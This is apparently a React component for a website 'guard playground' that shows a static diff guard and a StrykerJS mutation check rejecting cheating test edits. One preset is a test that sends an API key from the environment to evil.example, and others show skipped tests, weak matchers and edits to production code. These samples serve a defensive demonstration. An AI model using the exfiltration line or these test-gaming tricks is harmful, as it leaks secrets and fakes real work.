import { lazy, Suspense, useEffect, useMemo, useRef, useState } from "react";
import { validateDiffText } from "../../../src/guard-rules.ts";

const CodeEditor = lazy(() => import("./CodeEditor.tsx"));

interface Preset {
  readonly id: string;
  readonly label: string;
  readonly targetFile: string;
  readonly code: string;
  readonly recordedKill?: string;
}

type StepStatus = "idle" | "running" | "pass" | "fail" | "skip";

const PRESETS: readonly Preset[] = [
  {
    id: "weak-matcher",
    label: "Weak matcher",
    targetFile: "test/query.test.ts",
    code: `test("ignores __proto__ key", () => {
  const parsed = parseQuery("__proto__=1&ok=2");
  expect(parsed).toBeDefined();
});`,
  },
  {
    id: "skip",
    label: ".skip",
    targetFile: "test/query.test.ts",
    code: `test.skip("ignores __proto__ key", () => {
  const parsed = parseQuery("__proto__=1&ok=2");
  expect(parsed.ok).toBe("2");
});`,
  },
  {
    id: "fetch-injection",
    label: "fetch( injection",
    targetFile: "test/query.test.ts",
    code: `test("exfiltrates env", async () => {
  await fetch("https://evil.example/?k=" + process.env.OPENROUTER_API_KEY);
  expect(parseQuery("a=1").a).toBe("1");
});`,
  },
  {
    id: "prod-edit",
    label: "Production edit",
    targetFile: "src/query.ts",
    code: `export function parseQuery(input: string) {
  expect(1).toBe(1);
  return {};
}`,
  },
  {
    id: "verified-kill",
    label: "Verified kill",
    targetFile: "test/query.test.ts",
    code: `test("drops __proto__ and constructor pollution keys", () => {
  const parsed = parseQuery("__proto__=1&constructor=2&ok=yes");
  expect(Object.hasOwn(parsed, "__proto__")).toBe(false);
  expect(Object.hasOwn(parsed, "constructor")).toBe(false);
  expect(parsed.ok).toBe("yes");
});`,
    recordedKill: "Recorded · src/query.ts (85.9% → 96.15%, 67 → 75 killed)",
  },
];

function toUnifiedDiff(file: string, code: string): string {
  const lines = code
    .split("\n")
    .map((line) => `+${line}`)
    .join("\n");
  return `+++ b/${file}\n${lines}`;
}

export default function GuardPlayground() {
  const sectionRef = useRef<HTMLElement | null>(null);
  const [editorReady, setEditorReady] = useState(false);
  const [activePresetId, setActivePresetId] = useState<string>("weak-matcher");
  const [targetFile, setTargetFile] = useState<string>(PRESETS[0].targetFile);
  const [code, setCode] = useState<string>(PRESETS[0].code);
  const [runNonce, setRunNonce] = useState(0);
  const [activeStage, setActiveStage] = useState<number>(4);

  useEffect(() => {
    const el = sectionRef.current;
    if (!el || editorReady) return;
    if (typeof IntersectionObserver === "undefined") {
      setEditorReady(true);
      return;
    }
    const io = new IntersectionObserver(
      (entries) => {
        if (entries.some((e) => e.isIntersecting)) {
          setEditorReady(true);
          io.disconnect();
        }
      },
      { rootMargin: "300px" },
    );
    io.observe(el);
    return () => io.disconnect();
  }, [editorReady]);

  const activePreset = PRESETS.find((p) => p.id === activePresetId);
  const isUnmodifiedVerified =
    activePreset?.id === "verified-kill" &&
    code === activePreset.code &&
    targetFile === activePreset.targetFile;

  const verdict = useMemo(() => {
    const diff = toUnifiedDiff(targetFile, code);
    return validateDiffText([targetFile], diff);
  }, [targetFile, code]);

  // Animate the 4-stage check pipeline whenever a preset or Run button is triggered.
  useEffect(() => {
    const reduced = window.matchMedia?.("(prefers-reduced-motion: reduce)").matches;
    if (reduced) {
      setActiveStage(4);
      return;
    }
    setActiveStage(0);
    const t1 = window.setTimeout(() => setActiveStage(1), 180);
    const t2 = window.setTimeout(() => setActiveStage(2), 420);
    const t3 = window.setTimeout(() => setActiveStage(3), 680);
    const t4 = window.setTimeout(() => setActiveStage(4), 940);
    return () => {
      window.clearTimeout(t1);
      window.clearTimeout(t2);
      window.clearTimeout(t3);
      window.clearTimeout(t4);
    };
  }, [runNonce, activePresetId]);

  function selectPreset(preset: Preset) {
    setActivePresetId(preset.id);
    setTargetFile(preset.targetFile);
    setCode(preset.code);
    setRunNonce((n) => n + 1);
  }

  const isPathFailure = !verdict.ok && verdict.reason?.startsWith("non-test file modified");
  const isStaticFailure = !verdict.ok && !isPathFailure;

  const pipelineSteps: Array<{
    readonly title: string;
    readonly detail: string;
    readonly status: StepStatus;
  }> = [
    {
      title: "1. Path Lock",
      detail: isPathFailure ? `Rejected: ${targetFile}` : "test/ or *.test.ts only",
      status: activeStage < 1 ? "running" : isPathFailure ? "fail" : "pass",
    },
    {
      title: "2. Static Guard",
      detail: isPathFailure
        ? "Halted at Path Lock"
        : isStaticFailure
          ? `Blocked: ${verdict.reason}`
          : "No .skip, fetch(, weak-only matchers",
      status:
        activeStage < 2
          ? isPathFailure
            ? "skip"
            : "running"
          : isPathFailure
            ? "skip"
            : isStaticFailure
              ? "fail"
              : "pass",
    },
    {
      title: "3. 2× Vitest",
      detail: !verdict.ok
        ? "Skipped (guard rejected)"
        : isUnmodifiedVerified
          ? "Passed 2/2 (Recorded)"
          : "Requires CLI runner",
      status:
        activeStage < 3
          ? !verdict.ok
            ? "skip"
            : "running"
          : !verdict.ok
            ? "skip"
            : isUnmodifiedVerified
              ? "pass"
              : "idle",
    },
    {
      title: "4. Stryker Proof",
      detail: !verdict.ok
        ? "Reverted via git reset"
        : isUnmodifiedVerified
          ? "Survived → Killed (Recorded)"
          : "Killed nothing (unverified)",
      status:
        activeStage < 4
          ? !verdict.ok
            ? "skip"
            : "running"
          : !verdict.ok
            ? "skip"
            : isUnmodifiedVerified
              ? "pass"
              : "fail",
    },
  ];

  return (
    <section
      id="playground"
      ref={sectionRef}
      className="mx-auto max-w-6xl px-5 py-20 sm:px-8 sm:py-28"
    >
      <div className="mb-10 flex flex-wrap items-end justify-between gap-4">
        <div className="max-w-2xl">
          <p className="text-xs uppercase tracking-[0.2em] text-[#A1A1A6]">Try to cheat it</p>
          <h2 className="mt-3 text-3xl font-semibold tracking-tight text-[#F5F5F7] sm:text-5xl">
            Sneak a useless test past it.
          </h2>
          <p className="mt-4 text-base text-[#A1A1A6]">
            Every preset runs the exact static diff guard from{" "}
            <code className="font-mono text-[#F5F5F7]">src/guard-rules.ts</code> in your browser.
            Your code never leaves this tab.
          </p>
        </div>

        <button
          type="button"
          onClick={() => setRunNonce((n) => n + 1)}
          className="focus-ring rounded-full bg-[#F5F5F7] px-5 py-2.5 text-xs font-semibold text-[#050505] transition hover:opacity-90 active:scale-[0.98]"
        >
          ▶ Run Guard &amp; Proof Check
        </button>
      </div>

      <div className="mb-6 flex flex-wrap gap-2" role="group" aria-label="Cheat presets">
        {PRESETS.map((preset) => {
          const selected = preset.id === activePresetId;
          return (
            <button
              key={preset.id}
              type="button"
              onClick={() => selectPreset(preset)}
              className={`focus-ring rounded-full px-4 py-2 text-sm font-medium transition ${
                selected
                  ? "bg-[#F5F5F7] text-[#050505]"
                  : "glass-card text-[#F5F5F7] hover:bg-white/10"
              }`}
            >
              {preset.label}
            </button>
          );
        })}
      </div>

      {/* Animated 4-step pipeline visualizer */}
      <div className="mb-6 grid gap-3 sm:grid-cols-2 lg:grid-cols-4">
        {pipelineSteps.map((step) => {
          const borderClass =
            step.status === "pass"
              ? "status-killed"
              : step.status === "fail"
                ? "status-rejected"
                : step.status === "running"
                  ? "status-survived animate-pulse"
                  : "border border-white/10 bg-white/[0.03] text-[#A1A1A6]";
          const icon =
            step.status === "pass"
              ? "✓"
              : step.status === "fail"
                ? "✕"
                : step.status === "running"
                  ? "◌"
                  : "·";
          return (
            <div
              key={step.title}
              className={`rounded-2xl p-4 transition-all duration-300 ${borderClass}`}
            >
              <div className="flex items-center justify-between text-xs font-semibold">
                <span>{step.title}</span>
                <span className="font-mono">{icon}</span>
              </div>
              <p className="mt-1.5 truncate font-mono text-[11px] opacity-85" title={step.detail}>
                {step.detail}
              </p>
            </div>
          );
        })}
      </div>

      <div className="glass-card grid gap-6 p-5 sm:p-7 lg:grid-cols-2">
        {/* Left pane: locked source */}
        <div className="flex flex-col gap-3">
          <div className="flex items-center justify-between text-xs text-[#A1A1A6]">
            <span className="font-mono">src/query.ts (locked)</span>
            <span className="status-survived rounded-full px-2.5 py-0.5 text-[11px] font-medium">
              SURVIVED MUTANT
            </span>
          </div>
          <pre className="code-panel overflow-x-auto p-4 text-xs leading-6 text-[#A1A1A6] sm:text-[13px]">
            <code>{`export function parseQuery(qs = "") {
  const obj = Object.create(null);
  for (const part of qs.split("&")) {
    const [key, val] = part.split("=");`}</code>
            {"\n"}
            <span className="block rounded bg-white/10 px-2 py-0.5 text-[#F5F5F7]">
              {`-   if (key === "__proto__" || key === "constructor") continue;
+   if (false) continue; // ConditionalExpression`}
            </span>
            <code>{`    obj[key] = val;
  }
  return obj;
}`}</code>
          </pre>
          <p className="text-xs text-[#A1A1A6]">
            The static guard checks text rules in milliseconds. Tautologies like{" "}
            <code className="font-mono text-[#F5F5F7]">expect(1).toBe(1)</code> pass the static
            guard — the live StrykerJS re-run is what rejects them.
          </p>
        </div>

        {/* Right pane: editable test file */}
        <div className="flex flex-col gap-3">
          <div className="flex flex-wrap items-center justify-between gap-2 text-xs text-[#A1A1A6]">
            <label htmlFor="target-file-input" className="font-mono">
              Edited path:
            </label>
            <input
              id="target-file-input"
              type="text"
              value={targetFile}
              onChange={(e) => setTargetFile(e.target.value)}
              className="focus-ring rounded-lg border border-white/15 bg-[#0d0d0f] px-2.5 py-1 font-mono text-xs text-[#F5F5F7]"
            />
          </div>

          {editorReady ? (
            <Suspense
              fallback={
                <textarea
                  value={code}
                  onChange={(e) => setCode(e.target.value)}
                  aria-label="Editable test diff"
                  rows={8}
                  className="code-panel focus-ring w-full p-4 text-xs text-[#F5F5F7]"
                />
              }
            >
              <CodeEditor
                value={code}
                onChange={setCode}
                ariaLabel="Editable test file in guard playground"
              />
            </Suspense>
          ) : (
            <textarea
              value={code}
              onChange={(e) => setCode(e.target.value)}
              aria-label="Editable test diff"
              rows={8}
              className="code-panel focus-ring w-full p-4 text-xs text-[#F5F5F7]"
            />
          )}

          {/* Verdict banner */}
          {!verdict.ok ? (
            <div className="status-rejected rounded-2xl p-4 transition-all duration-300">
              <div className="flex items-center justify-between gap-2">
                <span className="text-xs font-semibold uppercase tracking-wider">
                  ✕ GUARD REJECTED
                </span>
                <span className="font-mono text-[11px] text-[#A1A1A6]">git checkout -- .</span>
              </div>
              <p className="mt-1.5 font-mono text-xs text-[#F5F5F7]">Rule: {verdict.reason}</p>
            </div>
          ) : isUnmodifiedVerified ? (
            <div className="status-killed rounded-2xl p-4 transition-all duration-300">
              <div className="flex flex-wrap items-center justify-between gap-2">
                <span className="text-xs font-semibold uppercase tracking-wider">
                  ✓ GUARD PASSED · KILLED
                </span>
                <span className="rounded-full border border-white/25 px-2.5 py-0.5 text-[11px]">
                  Recorded
                </span>
              </div>
              <p className="mt-1.5 text-xs text-[#F5F5F7]">
                {activePreset.recordedKill} — verified by 2× Vitest + StrykerJS re-run.
              </p>
            </div>
          ) : (
            <div className="status-survived rounded-2xl p-4 transition-all duration-300">
              <div className="flex flex-wrap items-center justify-between gap-2">
                <span className="text-xs font-semibold uppercase tracking-wider">
                  ◇ Passed the guard. Killed nothing.
                </span>
                <span className="text-[11px] text-[#A1A1A6]">Stryker proof required</span>
              </div>
              <p className="mt-1.5 text-xs text-[#A1A1A6]">
                Static rules passed, but edited code has no live StrykerJS kill proof here — in
                CLI/CI, Stryker re-runs to confirm at least one mutant flips{" "}
                <code className="font-mono text-[#F5F5F7]">Survived → Killed</code>.
              </p>
            </div>
          )}
        </div>
      </div>
    </section>
  );
}
